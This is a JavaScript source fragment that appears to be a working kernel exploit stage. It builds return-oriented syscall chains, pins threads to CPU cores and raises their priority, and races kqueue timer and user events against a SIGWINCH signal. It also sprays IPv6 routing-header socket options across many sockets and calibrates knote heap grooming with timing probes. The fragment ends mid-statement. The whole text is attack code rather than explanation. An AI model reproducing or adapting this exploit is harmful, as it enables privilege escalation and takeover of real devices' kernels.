const PREDEL_ID = 0x41355003, FINAL_ID = 0x41355004;
const FILL_ID = 0x41355005;
const HRT2_ID = 0x41355006, USER1_ID = 0x41355007;
const USER2_ID = 0x41355008;
const GATE_UDATA = 0x4135a501;
const PREDEL_UDATA = 0x4135a502;
const FINAL_UDATA = 0x4135a503;
const HRT2_UDATA = 0x4135a504;
const USER1_UDATA = 0x4135a505;
const USER2_UDATA = 0x4135a506;
const STOCK_ID = 0x4b53544b;
const STOCK_UDATA = 0x4b53a501;
const KNOTE_PROBE_BASE = 0x4b500000;
const KNOTE_TAIL_BASE = 0x4b540000;
setUserKev(setup, 0x00, GATE_ID,
EV_ADD | EV_CLEAR, 0, 0, GATE_UDATA);
setUserKev(setup, 0x20, PREDEL_ID,
EV_ADD | EV_CLEAR, 0, 0, PREDEL_UDATA);
setUserKev(setup, 0x40, FINAL_ID,
EV_ADD | EV_CLEAR, 0, 0, FINAL_UDATA);
setUserKev(setup, 0x60, FILL_ID,
EV_ADD | EV_CLEAR, 0, 0, 0);
setHrtKev(changes, 0, HRT_ID,
EV_ADD | EV_ONESHOT | EV_DISABLE, bt.addr);
setUserKev(changes, 0x20, GATE_ID, 0,
NOTE_TRIGGER, 0, GATE_UDATA);
for (let i = 0; i < count; i++)
setUserKev(changes, (i + 2) * 0x20, FILL_ID,
EV_ADD | EV_CLEAR,
(NOTE_FFCOPY | (i & 0x00ffffff)) >>> 0, i, 0);
setUserKev(changes, (count + 2) * 0x20, PREDEL_ID,
0, NOTE_TRIGGER, 0, PREDEL_UDATA);
setHrtKev(changes, (count + 3) * 0x20,
HRT_ID, EV_DELETE, 0);
setUserKev(changes, (count + 4) * 0x20, USER1_ID,
EV_ADD | EV_CLEAR, 0, 0, USER1_UDATA);
setUserKev(changes, (count + 5) * 0x20, USER2_ID,
EV_ADD | EV_CLEAR, 0, 0, USER2_UDATA);
setHrtKev(changes, (count + 6) * 0x20, HRT2_ID,
EV_ADD | EV_ONESHOT, bt2.addr, HRT2_UDATA);
setUserKev(changes, (count + 7) * 0x20, FINAL_ID,
0, NOTE_TRIGGER, 0, FINAL_UDATA);
changes.dv.setUint32(nchanges * 0x20, CANARY0, true);
changes.dv.setUint32(nchanges * 0x20 + 4, CANARY1, true);
changes.dv.setUint32(nchanges * 0x20 + 8,
(CANARY0 ^ 0xffffffff) >>> 0, true);
changes.dv.setUint32(nchanges * 0x20 + 12,
(CANARY1 ^ 0xffffffff) >>> 0, true);
setUserKev(workerGateExpected, 0, GATE_ID,
EV_CLEAR, 0, 0, GATE_UDATA);
setUserKev(stockChange, 0, STOCK_ID,
EV_ADD | EV_DISABLE | EV_CLEAR,
0, 0, STOCK_UDATA);
for (let i = 0; i < KNOTE_TAIL; i++)
setUserKev(knoteTailChanges, i * 0x20,
(KNOTE_TAIL_BASE + i) >>> 0,
EV_ADD | EV_DISABLE | EV_CLEAR,
0, 0, (KNOTE_TAIL_BASE ^ i) >>> 0);
const getAffinity = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.cpuset_getaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, dst.addr).i32;
});
};
const setAffinity = function (src) {
return invoke(function () {
return sc(SYS.cpuset_setaffinity,
CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, src.addr).i32;
});
};
const getPriority = function (dst) {
dst.u8.fill(0);
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_LOOKUP,
0, dst.addr).i32;
});
};
const setPriority = function (src) {
return invoke(function () {
return sc(SYS.rtprio_thread, RTP_SET,
0, src.addr).i32;
});
};
const sockets = [];
const socketClosed = [];
let kq = -1, groomKq = -1, stockKq = -1;
let installed = false, workerTask = null;
let workerResult = null, workerComplete = false;
let riskFired = false, mainReturned = false;
let setupResult = null, queryResult = null;
let queryExact = false, transactionExact = false;
let witnessExact = false, user2Witness = false;
let hrt2Witness = false, user1Unexpected = false;
let barrier = null, barrierPassed = false;
let signalDrain = null, signalDrainPassed = false;
let mainTouched = false, mainSchedulingRestored = false;
let workerSchedulingRestored = false;
let handlerRestored = false, maskRestored = false;
let kqClose = null, groomKqClose = null;
let stockKqClose = null, socketCleanup = null;
let cleanupVerified = false, stage = null;
let mainRequested = null, mainRestoreReadback = null;
let mainImmediateRestore = null;
let handlerVerifyInstalled = false;
let planAudit = null;
let knoteCalibration = null, knoteTailState = null;
let stockSetup = null;
let prefireWorkerRelease = null;
let criticalStartedAtMs = null, queryElapsedMs = null;
let cmsgPreflight = null;
let prewarm = { attempted: false, pktoptsSetOk: 0,
pktoptsExpected: TOTAL_SOCKETS,
complete: false, samePinnedCore: false,
pktoptsPersisted: false,
purpose:
"precreate pktopts and warm option25 before native phase-force" };
let phaseState = null;
const pushUnique = function (a, v) {
if (v >= 0 && a.indexOf(v) < 0) a.push(v);
};
const deferAll = function () {
result.cleanupDeferred = true;
result.powerCycleRequired = true;
result.handlerHeld = installed;
hrtDeferredState = true;
if (kq >= 0) pushUnique(hrtDeferredKqs, kq);
if (groomKq >= 0)
pushUnique(hrtDeferredKqs, groomKq);
if (stockKq >= 0)
pushUnique(hrtDeferredKqs, stockKq);
for (let i = 0; i < sockets.length; i++)
if (!socketClosed[i])
pushUnique(hrtDeferredFds, sockets[i]);
};
const closeBareSockets = function () {
let closed = 0;
for (let i = 0; i < sockets.length; i++) {
const r = invoke(function () {
return sc(SYS.close, sockets[i]).i32;
});
if (r.returned && r.rc === 0) {
closed++; socketClosed[i] = true;
}
}
return { total: sockets.length, closed: closed };
};
const clearCloseSockets = function () {
let cleared = 0, closed = 0;
const open = [];
for (let i = 0; i < sockets.length; i++) {
const cr = invoke(function () {
return sc(SYS.setsockopt, sockets[i],
IPPROTO_IPV6_A5, IPV6_RTHDR_A5,
0, 0).i32;
});
if (cr.returned && cr.rc === 0) cleared++;
const fr = invoke(function () {
return sc(SYS.close, sockets[i]).i32;
});
if (fr.returned && fr.rc === 0) {
closed++; socketClosed[i] = true;
}
else open.push(sockets[i]);
}
return { total: sockets.length, cleared: cleared,
closed: closed, open: open };
};
hrtA4TransactionActive = true;
try {
const maskRc = sc(SYS.sigprocmask, 0, 0,
maskBefore.addr).i32;
const mask0 = maskBefore.dv.getUint32(0, true) >>> 0;
if (maskRc !== 0 || (mask0 & SIGWINCH_MASK))
throw new Error("sigwinch-not-unblocked");
result.signalUnblocked = true;
let rc = sc(SYS.thr_self, tid.addr).i32;
const mainTid = tid.dv.getUint32(0, true) >>> 0;
if (rc !== 0 || !mainTid)
throw new Error("thr-self");
rc = sc(SYS.thr_kill, mainTid, 0).i32;
if (rc !== 0) throw new Error("thr-kill-zero-preflight");
const msa = getAffinity(mainSavedMask);
const msp = getPriority(mainSavedPrio);
if (msa.rc !== 0 || msp.rc !== 0)
throw new Error("save-main-scheduling");
if (!(mainSavedMask.u8[(coreMain / 8) | 0]
& (1 << (coreMain & 7))))
throw new Error("main-core-not-allowed");
mainOneMask.u8[(coreMain / 8) | 0]
= 1 << (coreMain & 7);
mainWorkPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
mainWorkPrio.dv.setUint16(2, RTP, true);
workerOneMask.u8[(coreWorker / 8) | 0]
= 1 << (coreWorker & 7);
workerWorkPrio.dv.setUint16(0, RTP_PRIO_FIFO, true);
workerWorkPrio.dv.setUint16(2, WORKER_RTP, true);
const workerReadCtx = makeCtx("hrt-a5-worker-read", 0x3000);
if (!workerReadCtx) throw new Error("worker-read-context");
let wrb = chain(workerReadCtx)
.args([CPU_LEVEL_WHICH, CPU_WHICH_TID, CURRENT_TID,
0x10, workerSavedMask.addr])
.call(stubAddr.get(SYS.cpuset_getaffinity))
.saveRax(workerReadMaskRc.addr)
.args([RTP_LOOKUP, 0, workerSavedPrio.addr])
.call(stubAddr.get(SYS.rtprio_thread))
.saveRax(workerReadPrioRc.addr)
.store(workerReadDone.addr, 1).end();
layout(workerReadCtx, wrb.insts, wrb.targetIdx);
let wrt = rpc("fire", workerReadCtx.S.low,
workerReadCtx.S.hi);
let wrr = await waitTask(wrt, 1000);
if (!wrr.done) wrr = await waitTask(wrt, 2200);
if (!wrr.done) {
hrtPinnedPhaseUnknown = true;
throw new Error("worker-read-unknown");
}
if (wrr.value !== true
|| (p.read4(workerReadDone.addr) >>> 0) !== 1
|| readI32(workerReadMaskRc) !== 0
|| readI32(workerReadPrioRc) !== 0
|| !(workerSavedMask.u8[(coreWorker / 8) | 0]
& (1 << (coreWorker & 7))))
throw new Error("worker-scheduling-read");
for (let i = 0; i < TOTAL_SOCKETS; i++) {
const fd = sc(SYS.socket, AF_INET6_A5,
SOCK_DGRAM_A5, 0).i32;
if (fd < 0)
throw new Error("open-" + TOTAL_SOCKETS
+ "-sockets");
sockets.push(fd);
socketClosed.push(false);
}
kq = sc(SYS.kqueue).i32;
if (kq < 0) throw new Error("kqueue");
setupResult = invoke(function () {
return sc(SYS.kevent, kq, setup.addr, 4,
0, 0, 0).i32;
});
if (!setupResult.returned || setupResult.rc !== 0)
throw new Error("setup-user-filters");
groomKq = sc(SYS.kqueue).i32;
if (groomKq < 0)
throw new Error("groom-kqueue");
stockKq = sc(SYS.kqueue).i32;
if (stockKq < 0)
throw new Error("stock-kqueue");
rc = sc(SYS.sigaction, SIGWINCH,
sa.addr, oldSa.addr).i32;
if (rc !== 0) throw new Error("install-sigwinch-handler");
installed = true;
result.caughtHandlerInstalled = true;
rc = sc(SYS.sigaction, SIGWINCH, 0,
verifySa.addr).i32;
const maskInstallRc = sc(SYS.sigprocmask, 0, 0,
maskInstalled.addr).i32;
handlerVerifyInstalled = rc === 0
&& bytesEqual(sa, verifySa, 0x20)
&& maskInstallRc === 0
&& bytesEqual(maskBefore, maskInstalled, 0x10)
&& !(maskInstalled.dv.getUint32(0, true)
& SIGWINCH_MASK);
if (!handlerVerifyInstalled)
throw new Error("verify-sigwinch-handler");
const workerAbortCtx = makeCtx("hrt-a5-worker-abort", 0x4000);
const workerActionCtx = makeCtx("hrt-a5-worker-action", 0x5000);
const workerVerifyCtx = makeCtx("hrt-a5-worker-verify", 0x2000);
const workerWaitCtx = makeCtx("hrt-a5-worker-wait", 0x5000);
const mainAbortCtx = makeCtx("hrt-a5-main-abort", 0x5000);
const mainSuccessCtx = makeCtx("hrt-a5-main-success", 0x5000);
const mainDispatchCtx = makeCtx("hrt-a5-main-dispatch", 0x3000);
const mainPhaseCtx = makeCtx("hrt-a5-main-phase", 0x20000);
const mainKnoteTailCtx = makeCtx("hrt-a5-knote-tail", 0x18000);
const knoteProbeCtx = makeCtx("hrt-a5-knote-probe", 0x5000);
if (!workerAbortCtx || !workerActionCtx
|| !workerVerifyCtx || !workerWaitCtx
|| !mainAbortCtx || !mainSuccessCtx
|| !mainDispatchCtx || !mainPhaseCtx
|| !mainKnoteTailCtx || !knoteProbeCtx)
throw new Error("context-allocation");
const workerEnterRc = { setAffinity: workerPinRc,
setPriority: workerPrioRc,
checkAffinity: workerPinCheckRc,
checkPriority: workerPrioCheckRc };
const workerLeaveRc = { restoreAffinity: workerRestoreRc,
restorePriority: workerRestorePrioRc,
checkAffinity: workerRestoreCheckRc,
checkPriority: workerRestorePrioCheckRc };
const mainLeaveRc = { restoreAffinity: mainRestoreRc,
restorePriority: mainRestorePrioRc,
checkAffinity: mainRestoreCheckRc,
checkPriority: mainRestorePrioCheckRc };
let wab = chain(workerAbortCtx)
.store(workerAbort.addr, ABORT);
wab = appendHrtNativeScheduleLeave(wab, CURRENT_TID,
workerSavedMask, workerSavedPrio, workerLeaveRc,
workerRestoredMask, workerRestoredPrio)
.store(workerDone.addr, DONE).end();
layout(workerAbortCtx, wab.insts, wab.targetIdx);
const workerAbortStart = ctxStart(workerAbortCtx);
let wac = chain(workerActionCtx)
.store(workerEventOk.addr, EVENT_OK);
wac = wac.args([mainReturnedMarker.addr,
mainReturnedZero.addr, 8])
.call(memcmpTarget)
.saveRax(workerSawNotReturnedPreKillRc.addr);
wac = appendTsc(wac, workerPreKillTsc)
.args([mainTid, SIGWINCH])
.call(stubAddr.get(SYS.thr_kill))
.saveRax(workerKillRc.addr);
wac = appendTsc(wac, workerPostKillTsc)
.args([mainReturnedMarker.addr,
mainReturnedZero.addr, 8])
.call(memcmpTarget)
.saveRax(workerSawNotReturnedPostKillRc.addr)
.args([kq, 0, 0, workerPostOut.addr, 1,
zeroTimeout.addr])
.call(stubAddr.get(SYS.kevent))
.saveRax(workerPollRc.addr);
wac = appendTsc(wac, workerPostPollTsc);
wac = appendHrtNativeScheduleLeave(wac, CURRENT_TID,
workerSavedMask, workerSavedPrio, workerLeaveRc,
workerRestoredMask, workerRestoredPrio)
.store(workerDone.addr, DONE).end();
layout(workerActionCtx, wac.insts, wac.targetIdx);
const workerActionStart = ctxStart(workerActionCtx);
let wvb = chain(workerVerifyCtx)
.args([workerGateOut.addr,
workerGateExpected.addr, 10])
.call(memcmpTarget).saveRax(workerCmpRc.addr)
.rawList(branchSuffix(0, workerActionStart,
workerAbortStart)).seal();
layout(workerVerifyCtx, wvb.insts, wvb.targetIdx);
const workerVerifyStart = ctxStart(workerVerifyCtx);
let wwb = appendHrtNativeScheduleEnter(
chain(workerWaitCtx), CURRENT_TID,
workerOneMask, workerWorkPrio, workerEnterRc,
workerCheckMask, workerCheckPrio)
.store(workerPinDone.addr, 1)
.store(workerReady.addr, READY)
.args([kq, 0, 0, workerGateOut.addr, 1,
workerTimeout.addr])
.call(stubAddr.get(SYS.kevent))
.saveRax(workerWaitRc.addr)
.rawList(branchSuffix(-1, workerVerifyStart,
workerAbortStart)).seal();
layout(workerWaitCtx, wwb.insts, wwb.targetIdx);
let mab = appendTsc(chain(mainAbortCtx),
mainCriticalReturnTsc);
mab = appendTsc(mab, mainReturnTsc)
.store(mainReturnedMarker.addr, MAIN_RETURNED)
.rawRepeat(T.ret, 1);
mab = appendHrtNativeScheduleLeave(mab, CURRENT_TID,
mainSavedMask, mainSavedPrio, mainLeaveRc,
mainNativeMask, mainNativePrio)
.store(mainPath.addr, MAIN_ABORT)
.store(mainRestoreDone.addr, 1).end();
layout(mainAbortCtx, mab.insts, mab.targetIdx);
const mainAbortStart = ctxStart(mainAbortCtx);
let msb = appendTsc(chain(mainSuccessCtx),
mainCriticalReturnTsc);
msb = appendTsc(msb, mainReturnTsc)
.store(mainReturnedMarker.addr, MAIN_RETURNED)
.rawRepeat(T.ret, 1);
msb = appendHrtNativeScheduleLeave(msb, CURRENT_TID,
mainSavedMask, mainSavedPrio, mainLeaveRc,
mainNativeMask, mainNativePrio)
.store(mainPath.addr, MAIN_SUCCESS)
.store(mainRestoreDone.addr, 1).end();
layout(mainSuccessCtx, msb.insts, msb.targetIdx);
const mainSuccessStart = ctxStart(mainSuccessCtx);
let mdb = chain(mainDispatchCtx)
.store(phasePassed.addr, 1)
.store(riskReached.addr, 1)
.store(mainEnteredMarker.addr, MAIN_ENTERED);
mdb = appendTsc(mdb, mainDispatchEnterTsc)
.args([kq, changes.addr, nchanges, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(mainRc.addr)
.rawList(branchSuffix(0, mainSuccessStart,
mainAbortStart)).seal();
layout(mainDispatchCtx, mdb.insts, mdb.targetIdx);
const mainDispatchStart = ctxStart(mainDispatchCtx);
let phaseSlot = 0;
const phaseA = function (b, socketIndex) {
const dst = phaseRc.addr.add32(phaseSlot++ * 8);
return b.args([sockets[socketIndex],
IPPROTO_IPV6_A5, IPV6_2292PKTOPTIONS_A5,
rthdrCmsg.addr, RTHDR_CMSG_LEN])
.call(stubAddr.get(SYS.setsockopt))
.saveRax(dst);
};
const phaseF = function (b, socketIndex) {
const dst = phaseRc.addr.add32(phaseSlot++ * 8);
return b.args([sockets[socketIndex],
IPPROTO_IPV6_A5, IPV6_RTHDR_A5, 0, 0])
.call(stubAddr.get(SYS.setsockopt))
.saveRax(dst);
};
let mpb = appendTsc(chain(mainPhaseCtx), mainPreTsc);
for (let i = 0; i < 256; i++) mpb = phaseA(mpb, i);
for (let i = 0; i < 256; i++) mpb = phaseF(mpb, i);
for (let i = 127; i <= 254; i++) mpb = phaseA(mpb, i);
for (let i = 128; i <= 254; i++) mpb = phaseF(mpb, i);
for (let i = 128; i <= 254; i++) mpb = phaseA(mpb, i);
if (phaseSlot !== PHASE_CALLS)
throw new Error("phase-plan-call-count");
mpb = mpb.args([phaseRc.addr, phaseZero.addr,
PHASE_CALLS * 8])
.call(memcmpTarget).saveRax(phaseCmpRc.addr)
.rawList(branchSuffix(0, mainDispatchStart,
mainAbortStart)).seal();
layout(mainPhaseCtx, mpb.insts, mpb.targetIdx);
const mainPhaseStart = ctxStart(mainPhaseCtx);
let kpb = appendTsc(chain(knoteProbeCtx),
knoteProbeBefore)
.args([groomKq, knoteProbeChange.addr,
1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(knoteProbeRc.addr);
kpb = appendTsc(kpb, knoteProbeAfter).end();
layout(knoteProbeCtx, kpb.insts, kpb.targetIdx);
let ktb = chain(mainKnoteTailCtx)
.store(knoteTailEntered.addr, 1);
for (let i = 0; i < KNOTE_TAIL; i++) {
ktb = ktb.args([groomKq,
knoteTailChanges.addr.add32(i * 0x20),
1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(knoteTailStatus.addr.add32(i * 8));
}
ktb = ktb.args([stockKq])
.call(stubAddr.get(SYS.close))
.saveRax(knoteTailStatus.addr.add32(
KNOTE_TAIL * 8))
.store(stockCloseMarker.addr, 1)
.args([knoteTailStatus.addr, knoteTailZero.addr,
(KNOTE_TAIL + 1) * 8])
.rawRepeat(T.ret, 1)
.call(memcmpTarget)
.saveRax(knoteTailCmpRc.addr)
.rawList(branchSuffix(0, mainPhaseStart,
mainAbortStart)).seal();
layout(mainKnoteTailCtx, ktb.insts, ktb.targetIdx);
const countAddr = function (insts, addr) {
let n = 0;
for (let i = 0; i < insts.length; i++)
if (insts[i] && typeof insts[i] === "object"
&& sameI64(insts[i], addr)) n++;
return n;
};
planAudit = {
workerWaitKevents: countAddr(wwb.insts,
stubAddr.get(SYS.kevent)),
workerActionKevents: countAddr(wac.insts,
stubAddr.get(SYS.kevent)),
workerActionKills: countAddr(wac.insts,
stubAddr.get(SYS.thr_kill)),
workerAbortKills: countAddr(wab.insts,
stubAddr.get(SYS.thr_kill)),
mainDispatchKevents: countAddr(mdb.insts,
stubAddr.get(SYS.kevent)),
mainDispatchSprays: countAddr(mdb.insts,
stubAddr.get(SYS.setsockopt)),
mainPhaseSockopts: countAddr(mpb.insts,
stubAddr.get(SYS.setsockopt)),
mainPhasePayloadRefs: countAddr(mpb.insts,
rthdrCmsg.addr),
mainPhaseMemcmps: countAddr(mpb.insts,
memcmpTarget),
mainPhaseKevents: countAddr(mpb.insts,
stubAddr.get(SYS.kevent)),
mainPhaseKills: countAddr(mpb.insts,
stubAddr.get(SYS.thr_kill)),
mainSuccessSockopts: countAddr(msb.insts,
stubAddr.get(SYS.setsockopt)),
mainAbortSockopts: countAddr(mab.insts,
stubAddr.get(SYS.setsockopt)),
probeKevents: countAddr(kpb.insts,
stubAddr.get(SYS.kevent)),
tailKevents: countAddr(ktb.insts,
stubAddr.get(SYS.kevent)),
tailCloses: countAddr(ktb.insts,
stubAddr.get(SYS.close)),
tailMemcmps: countAddr(ktb.insts, memcmpTarget),
tailHrtRefs: countAddr(ktb.insts, bt.addr),
tailPhaseEntryRefs: countAddr(ktb.insts,
mainPhaseStart),
criticalRecords: nchanges,
criticalExistingTouches: 1 + count + 1,
oldHrtFirst: changes.dv.getUint32(0, true)
=== HRT_ID
&& changes.dv.getInt16(8, true) === EVFILT_HRT
&& changes.dv.getUint16(10, true)
=== (EV_ADD | EV_ONESHOT | EV_DISABLE)
&& sameI64(p.read8(changes.addr.add32(16)),
bt.addr),
suffixExact:
changes.dv.getUint32((count + 3) * 0x20,
true) === HRT_ID
&& changes.dv.getUint16(
(count + 3) * 0x20 + 10, true)
=== EV_DELETE
&& changes.dv.getUint32(
(count + 4) * 0x20, true) === USER1_ID
&& changes.dv.getInt16(
(count + 4) * 0x20 + 8, true)
=== EVFILT_USER
&& changes.dv.getUint16(
(count + 4) * 0x20 + 10, true)
=== (EV_ADD | EV_CLEAR)
&& changes.dv.getUint32(
(count + 4) * 0x20 + 24, true)
=== USER1_UDATA
&& changes.dv.getUint32(
(count + 5) * 0x20, true) === USER2_ID
&& changes.dv.getInt16(
(count + 5) * 0x20 + 8, true)
=== EVFILT_USER
&& changes.dv.getUint16(
(count + 5) * 0x20 + 10, true)
=== (EV_ADD | EV_CLEAR)
&& changes.dv.getUint32(
(count + 5) * 0x20 + 24, true)
=== USER2_UDATA
&& changes.dv.getUint32(
(count + 6) * 0x20, true) === HRT2_ID
&& changes.dv.getInt16(
(count + 6) * 0x20 + 8, true)
=== EVFILT_HRT
&& changes.dv.getUint16(
(count + 6) * 0x20 + 10, true)
=== (EV_ADD | EV_ONESHOT)
&& sameI64(p.read8(changes.addr.add32(
(count + 6) * 0x20 + 16)), bt2.addr)
&& changes.dv.getUint32(
(count + 6) * 0x20 + 24, true)
=== HRT2_UDATA
&& changes.dv.getUint32(
(count + 7) * 0x20, true) === FINAL_ID
&& changes.dv.getInt16(
(count + 7) * 0x20 + 8, true)
=== EVFILT_USER
&& changes.dv.getUint32(
(count + 7) * 0x20 + 12, true)
=== NOTE_TRIGGER
};
planAudit.passed = planAudit.workerWaitKevents === 1
&& planAudit.workerActionKevents === 1
&& planAudit.workerActionKills === 1
&& planAudit.workerAbortKills === 0
&& planAudit.mainDispatchKevents === 1
&& planAudit.mainDispatchSprays === 0
&& planAudit.mainPhaseSockopts === PHASE_CALLS
&& planAudit.mainPhasePayloadRefs
=== PHASE_SET_CALLS
&& planAudit.mainPhaseMemcmps === 1
&& planAudit.mainPhaseKevents === 0
&& planAudit.mainPhaseKills === 0
&& planAudit.mainSuccessSockopts === 0
&& planAudit.mainAbortSockopts === 0
&& planAudit.probeKevents === 1
&& planAudit.tailKevents === KNOTE_TAIL
&& planAudit.tailCloses === 1
&& planAudit.tailMemcmps === 1
&& planAudit.tailHrtRefs === 0
&& planAudit.tailPhaseEntryRefs >= 1
&& planAudit.criticalRecords === count + 8
&& planAudit.criticalExistingTouches === count + 2
&& planAudit.oldHrtFirst
&& planAudit.suffixExact;
if (!planAudit.passed)
throw new Error("native-plan-structural-audit");
mainTouched = true;
const setMainAffinity = setAffinity(mainOneMask);
const setMainPriority = setMainAffinity.rc === 0
? setPriority(mainWorkPrio)
: { returned: false, rc: -999, errno: -999 };
const checkMainAffinity = getAffinity(mainCheckMask);
const checkMainPriority = getPriority(mainCheckPrio);
mainRequested = { setAffinity: setMainAffinity,
setPriority: setMainPriority,
checkAffinity: checkMainAffinity,
checkPriority: checkMainPriority,
affinityMatches: checkMainAffinity.rc === 0
&& bytesEqual(mainCheckMask, mainOneMask, 16),
priorityMatches: checkMainPriority.rc === 0
&& bytesEqual(mainCheckPrio, mainWorkPrio, 4) };
if (setMainAffinity.rc !== 0 || setMainPriority.rc !== 0
|| !mainRequested.affinityMatches
|| !mainRequested.priorityMatches)
throw new Error("main-scheduling-preflight");
prewarm.attempted = true;
prewarm.samePinnedCore = true;
for (let i = 0; i < sockets.length; i++) {
const tr = invoke(function () {
return sc(SYS.setsockopt, sockets[i],
IPPROTO_IPV6_A5, IPV6_TCLASS_A5,
tclass.addr, 4).i32;
});
if (!tr.returned || tr.rc !== 0) {
prewarm.firstFailure = { index: i,
operation: "tclass-pktopts", result: tr };
throw new Error("pktopts-precreate-" + i);
}
prewarm.pktoptsSetOk++;
}
const pfSet = invoke(function () {
return sc(SYS.setsockopt, sockets[0],
IPPROTO_IPV6_A5, IPV6_2292PKTOPTIONS_A5,
rthdrCmsg.addr, RTHDR_CMSG_LEN).i32;
});
readback.u8.fill(0);
readbackLen.u8.fill(0);
readbackLen.dv.setUint32(0, RTHDR_LEN, true);
const pfGet = invoke(function () {
return sc(SYS.getsockopt, sockets[0],
IPPROTO_IPV6_A5, IPV6_RTHDR_A5,
readback.addr, readbackLen.addr).i32;
});
const pfLength = readbackLen.dv.getUint32(0, true);
const pfPayloadExact = pfGet.returned && pfGet.rc === 0
&& pfLength === RTHDR_LEN
&& bytesEqual(readback, rthdr, RTHDR_LEN);
const pfClear = invoke(function () {
return sc(SYS.setsockopt, sockets[0],
IPPROTO_IPV6_A5, IPV6_RTHDR_A5, 0, 0).i32;
});
cmsgPreflight = { option: IPV6_2292PKTOPTIONS_A5,
cmsgLength: RTHDR_CMSG_LEN, set: pfSet, get: pfGet,
readbackLength: pfLength,
payloadExact: pfPayloadExact, clear: pfClear,
passed: pfSet.returned && pfSet.rc === 0
&& pfPayloadExact && pfClear.returned
&& pfClear.rc === 0 };
result.sprayProtocolPreflight = cmsgPreflight;
if (!cmsgPreflight.passed)
throw new Error("2292-rthdr-preflight");
prewarm.complete = prewarm.pktoptsSetOk
=== TOTAL_SOCKETS && cmsgPreflight.passed;
prewarm.pktoptsPersisted = prewarm.complete;
if (!prewarm.complete)
throw new Error("pktopts-prewarm-incomplete");
stockSetup = invoke(function () {
return sc(SYS.kevent, stockKq,
stockChange.addr, 1, 0, 0, 0).i32;
});
if (!stockSetup.returned || stockSetup.rc !== 0)
throw new Error("stock-knote-add");
const probeSamples = [];
const probeRcs = [];
let knoteProbeStackRelayouts = 0;
let cadence = null;
for (let i = 0; i < KNOTE_PROBE_MAX; i++) {
for (let z = 0; z < 0x20; z++)
knoteProbeChange.u8[z] = 0;
setUserKev(knoteProbeChange, 0,
(KNOTE_PROBE_BASE + i) >>> 0,
EV_ADD | EV_DISABLE | EV_CLEAR,
0, 0, (KNOTE_PROBE_BASE ^ i) >>> 0);
knoteProbeBefore.u8.fill(0);
knoteProbeAfter.u8.fill(0);
knoteProbeRc.dv.setUint32(0,
RC_SENTINEL, true);
layout(knoteProbeCtx, kpb.insts, kpb.targetIdx);
knoteProbeStackRelayouts++;
triggerPrepared(knoteProbeCtx);
const prc = readI32(knoteProbeRc);
const cycles = qwordDelta(
readQword(knoteProbeAfter),
readQword(knoteProbeBefore));
probeRcs.push(prc);
probeSamples.push(cycles);
if (prc !== 0 || cycles === null
|| !Number.isFinite(cycles)
|| cycles <= 0)
throw new Error("knote-probe-sample-" + i);
if (i < KNOTE_BOUNDARIES
* KNOTE_CAPACITY) continue;
const candidate = [i - 2 * KNOTE_CAPACITY,
i - KNOTE_CAPACITY, i];
const local = candidate.map(function (index, which) {
const neighbors = [];
const lo = which === 2 ? -16 : -8;
const hi = which === 2 ? -1 : 8;
for (let d = lo; d <= hi; d++) {
if (d === 0) continue;
const at = index + d;
if (at >= 0 && at < probeSamples.length)
neighbors.push(probeSamples[at]);
}
const localMedian = median(neighbors);
const localP90 = percentile(neighbors, 0.90);
const value = probeSamples[index];
return { index: index, value: value,
localMedian: localMedian,
localP90: localP90,
ratio: value / localMedian,
excess: value - localMedian,
prominent: value / localMedian >= 1.08 };
});
const localMax = function (index, future) {
const value = probeSamples[index];
for (let d = -4; d <= (future ? 4 : -1); d++) {
if (d === 0) continue;
if (probeSamples[index + d] >= value)
return false;
}
return true;
};
const firstPeakStrong = local[0].ratio >= 1.5;
const repeatedPeaks = local[1].ratio >= 1.08
&& local[2].ratio >= 1.08;
const exactLocalMaxima = localMax(candidate[0], true)
&& localMax(candidate[1], true)
&& localMax(candidate[2], false);
if (firstPeakStrong && repeatedPeaks
&& exactLocalMaxima) {
cadence = { boundaries: candidate,
spacing: [KNOTE_CAPACITY,
KNOTE_CAPACITY],
boundaryCycles: local.map(function (x) {
return x.value;
}),
localEvidence: local,
firstPeakStrong: firstPeakStrong,
repeatedPeaks: repeatedPeaks,
exactLocalMaxima: exactLocalMaxima,
classifierRevision:
"strong-first-128x2-min-i384-v2",
classifier:
"strong first refill plus two local maxima exactly 128 apart",
samplesUsed: i + 1 };
break;
}
}
knoteCalibration = {
capacity: KNOTE_CAPACITY,
requiredBoundaries: KNOTE_BOUNDARIES,
maxSamples: KNOTE_PROBE_MAX,
sampleCount: probeSamples.length,
allRcZero: probeRcs.every(function (v) {
return v === 0;
}),
stackRelayouts: knoteProbeStackRelayouts,
singleUseCpuidSitesRewritten:
knoteProbeStackRelayouts === probeSamples.length,
guardIntact:
knoteProbeChange.dv.getUint32(0x20, true)
=== CANARY0
&& knoteProbeChange.dv.getUint32(0x24, true)
=== CANARY1
&& knoteProbeChange.dv.getUint32(0x28, true)
=== ((CANARY0 ^ CANARY1) >>> 0),
cadence: cadence,
exact: !!cadence
};
knoteCalibration.exact = knoteCalibration.exact
&& knoteCalibration.allRcZero
&& knoteCalibration.guardIntact
&& knoteCalibration.singleUseCpuidSitesRewritten;
result.knoteCalibration = knoteCalibration;
if (!knoteCalibration.exact)
throw new Error("knote-refill-cadence-not-exact");
workerTask = rpc("fire", workerWaitCtx.S.low,
workerWaitCtx.S.hi);
const readyDeadline = Date.now()
+ HRT_WORKER_READY_TIMEOUT_MS;
while (Date.now() < readyDeadline
&& (p.read4(workerReady.addr) >>> 0) !== READY) {}
const workerPinned =
(p.read4(workerReady.addr) >>> 0) === READY
&& (p.read4(workerPinDone.addr) >>> 0) === 1
&& readI32(workerPinRc) === 0
&& readI32(workerPrioRc) === 0
&& readI32(workerPinCheckRc) === 0
&& readI32(workerPrioCheckRc) === 0
&& bytesEqual(workerCheckMask, workerOneMask, 16)
&& bytesEqual(workerCheckPrio, workerWorkPrio, 4);
if (!workerPinned)
throw new Error("worker-native-not-ready");
if (readI32(workerWaitRc) !== RC_SENTINEL
|| (p.read4(workerDone.addr) >>> 0) !== 0)
throw new Error("worker-wait-ended-before-main");
let fireGateAge = null;
if (!explicitRiskOverride) {
